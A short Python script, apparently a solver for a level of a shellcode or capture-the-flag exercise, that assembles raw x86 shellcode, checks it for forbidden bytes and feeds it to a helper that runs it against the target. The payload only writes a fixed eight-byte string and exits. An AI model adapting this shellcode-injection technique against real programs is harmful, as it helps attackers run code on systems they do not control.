#!/usr/bin/env python3
import solve_level5 as s


def main():
    data = b"7890!!!!"
    # call over data to code; xchg ecx,[esp] loads low return address pointing at data.
    code = (
        b"\xe8" + len(data).to_bytes(4, "little") +
        data +
        bytes.fromhex(
            "870c24"          # xchg dword [rsp], ecx
            "31c0b004"        # eax=4 write
            "31db80c301"      # ebx=1
            "31d2b208"        # edx=8
            "cd80"            # int80
            "31c00401"        # eax=1 exit
            "31db"            # ebx=0
            "cd80"
        )
    )
    print("len", len(code), "bad", sorted(set(code) & s.BAD), code.hex())
    out = s.run_shellcode(code, post_send=None)
    print(out.decode("latin-1", errors="replace"))


if __name__ == "__main__":
    main()
